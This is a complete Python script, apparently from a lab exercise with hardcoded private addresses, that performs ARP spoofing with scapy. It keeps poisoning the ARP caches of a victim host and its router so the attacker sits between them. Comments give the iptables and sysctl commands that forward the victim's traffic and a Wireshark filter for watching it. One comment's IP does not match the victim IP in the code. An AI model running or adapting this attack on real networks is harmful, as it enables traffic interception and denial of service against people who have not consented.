# arp_spoofing.py
# N.B. Once this Python script is launched, the victim's internet connection will no longer work.
# To restore the victim's internet connection, the attacker must run the following commands on their own terminal:
#
#   sudo iptables -P FORWARD ACCEPT
#   sudo sysctl -w net.ipv4.ip_forward=1
#
# After that, the internet connection for the victim will be restored.
# In Wireshark, to monitor traffic from the victim: ip.src == 192.168.58.129
#
# Clears all entries from the system’s ARP/neighbor cache and shows detailed statistics before and after the flush.
# sudo ip -s -s neigh flush all



from scapy.all import ARP, send
import time

# Function to send ARP spoofing packets to the victim
def victim_spoof(victim_ip, victim_mac, fake_mac, fake_ip):
    # Create a forged ARP reply packet
    arp_reply = ARP()
    arp_reply.op = 2  # Operation type 2 means 'ARP reply' (is-at)
    arp_reply.pdst = victim_ip       # Target IP (the victim's IP address)
    arp_reply.hwdst = victim_mac     # Target MAC (the victim's MAC address)
    arp_reply.hwsrc = fake_mac       # Source MAC (attacker's MAC, pretending to be the router)
    arp_reply.psrc = fake_ip         # Source IP (spoofed IP, the router's IP)
    # Send the packet to the victim (silent mode)
    send(arp_reply, verbose=False)

# Function to send ARP spoofing packets to the router
def router_spoof(router_ip, router_mac, fake_mac, fake_ip):
    # Create a forged ARP reply packet
    arp_reply = ARP()
    arp_reply.op = 2  # Operation type 2 means 'ARP reply'
    arp_reply.pdst = router_ip       # Target IP (the router's IP address)
    arp_reply.hwdst = router_mac     # Target MAC (the router's MAC address)
    arp_reply.hwsrc = fake_mac       # Source MAC (attacker's MAC, pretending to be the victim)
    arp_reply.psrc = fake_ip         # Source IP (spoofed IP, the victim's IP)
    # Send the packet to the router (silent mode)
    send(arp_reply, verbose=False)


def victim_restore(victim_ip, victim_mac, router_ip, router_mac):
    # Create another ARP reply to inform the victim of the correct router MAC
    arp_response = ARP()
    arp_response.op = 2
    arp_response.pdst = victim_ip # Victim's IP address
    arp_response.hwdst = victim_mac # Victim's MAC address
    arp_response.hwsrc = router_mac # Router's MAC address
    arp_response.psrc = router_ip # Router's IP address
    send(arp_response)

    
def router_restore(victim_ip, victim_mac, router_ip, router_mac):
    # We create an ARP packet to send the correct mapping to the router's ARP cache
    arp_response = ARP()
    arp_response.op = 2
    arp_response.pdst = router_ip  # Router's IP address
    arp_response.hwdst = router_mac # Router's MAC address
    arp_response.hwsrc = victim_mac # Victim's MAC address
    arp_response.psrc = victim_ip  # Victim's IP address
    send(arp_response)


def leaving_quietly(victim_ip, victim_mac, router_ip, router_mac):
    # --- Restore the router's ARP table ---
    router_restore(victim_ip, victim_mac, router_ip, router_mac)

    # --- Restore the victim's ARP table (typically Windows) ---
    victim_restore(victim_ip, victim_mac, router_ip, router_mac)






# Check if the script is being executed directly (not imported as a module)
if __name__ == "__main__":
    # Define IP and MAC addresses (can be parameterized for flexibility)
    victim_ip = "192.168.25.128"          # Victim's IP address
    victim_mac = "00:0c:29:f7:58:9e"      # Victim's MAC address
    router_ip = "192.168.25.2"            # Router's IP address
    router_mac = "00:50:56:ee:55:0c"      # Router's MAC address
    attacker_mac = "00:0c:29:39:32:79"    # Attacker's MAC address

    try:
        # Infinite loop to continuously send ARP spoof packets
        while True:
            # Spoof the victim to believe the attacker is the router
            victim_spoof(victim_ip, victim_mac, attacker_mac, router_ip)
            # Spoof the router to believe the attacker is the victim
            router_spoof(router_ip, router_mac, attacker_mac, victim_ip)
            # Wait for 2 seconds before sending the next set of spoofed packetsrep
            time.sleep(2)
    except KeyboardInterrupt:
        # Graceful exit when the user presses Ctrl+C
        leaving_quietly(victim_ip, victim_mac, router_ip, router_mac)
        print("Exiting... ARP tables have been restored.")



# lato victim
# arp -a (router e attaccante dovrebbero avere stesso mac)


# per ripristinare: lato attaccante
# sudo iptables -P FORWARD ACCEPT
# sudo sysctl -w net.ipv4.ip_forward=1